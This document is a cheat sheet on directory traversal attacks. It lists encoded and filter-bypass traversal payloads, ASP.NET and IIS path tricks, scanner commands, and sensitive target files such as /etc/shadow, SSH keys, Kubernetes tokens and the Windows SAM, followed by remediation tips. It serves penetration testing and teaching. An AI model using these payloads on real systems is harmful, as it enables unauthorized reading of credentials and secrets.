# Directory Traversal Overview

## What is Directory Traversal?

Directory/path traversal = attackers access arbitrary files via `../` or equivalent encodings. Exposes configs, creds, source code.

## Attack Surface

- File download/display endpoints
- Image/document serving paths
- Template/include mechanisms
- File upload with path control
- Any param constructing FS paths

## Traversal Encoding Techniques

### Basic Sequences

```
../    ..\    ..\/
```

### URL Encoding

| Char | Encoded | Double Encoded |
|------|---------|---------------|
| `.` | `%2e` | `%252e` |
| `/` | `%2f` | `%252f` |
| `\` | `%5c` | `%255c` |

### Unicode Encoding

| Char | Encoded |
|------|---------|
| `.` | `%u002e` |
| `/` | `%u2215` |
| `\` | `%u2216` |

### Overlong UTF-8

| Char | Encoded |
|------|---------|
| `.` | `%c0%2e`, `%e0%40%ae`, `%c0%ae` |
| `/` | `%c0%af`, `%e0%80%af`, `%c0%2f` |
| `\` | `%c0%5c`, `%c0%80%5c` |

### Filter Bypass

| Technique | Payload |
|-----------|---------|
| Mangled (doubled) | `..././`, `...\.\` |
| Null byte | `%00` to truncate extension checks |
| Reverse proxy mismatch | `..;/` (Nginx passes, Tomcat traverses) |

## Exploit Techniques

### UNC Share (Windows)

```powershell
\\localhost\c$\windows\win.ini
```

Triggers NTLM auth to attacker server.

### ASP.NET Cookieless Session Bypass

Embed session IDs in URL to bypass path filters:

```
/(S(X))/admin/(S(X))/main.aspx
/WebForm/(S(X))/prot/(S(X))ected/target1.aspx
```

### IIS Short Name Enumeration

```bash
java -jar ./iis_shortname_scanner.jar 20 8 'https://target/bin::$INDEX_ALLOCATION/'
shortscan http://example.org/
```

### Java URL Protocol

```
url:file:///etc/passwd
url:http://127.0.0.1:8080
```

## Target Files

### Linux

```
/etc/passwd, /etc/shadow, /etc/hosts
/proc/self/environ, /proc/version, /proc/cmdline
/proc/net/arp, /proc/net/tcp
/proc/self/cwd/index.php
/home/$USER/.ssh/id_rsa, /home/$USER/.bash_history
/run/secrets/kubernetes.io/serviceaccount/token
/var/lib/mlocate/mlocate.db
```

### Windows

```
C:\Windows\win.ini
C:\windows\system32\license.rtf
c:\inetpub\wwwroot\web.config
c:\windows\repair\sam
c:\windows\repair\system
```

Full list: [soffensive/windowsblindread](https://github.com/soffensive/windowsblindread)

## Tools

| Tool | Description |
|------|-------------|
| [wireghoul/dotdotpwn](https://github.com/wireghoul/dotdotpwn) | Traversal fuzzer |
| [irsdl/IIS-ShortName-Scanner](https://github.com/irsdl/IIS-ShortName-Scanner) | IIS 8.3 scanner |
| [bitquark/shortscan](https://github.com/bitquark/shortscan) | IIS short name scanner |

## Remediation

- Allowlists for permitted paths
- Canonicalize, verify within intended dir
- Avoid passing user input to FS APIs
- chroot/jail
- Strip `../` recursively (not once)

## References

- [Directory traversal - PortSwigger](https://portswigger.net/web-security/file-path-traversal)
- [Cookieless ASPNET - IIS Path Traversal via Session Token Embedding](https://portswigger.net/research/bypassing-url-based-access-controls-in-asp-net)
- [CWE-40: Path Traversal UNC Share - CWE Mitre](https://cwe.mitre.org/data/definitions/40.html)
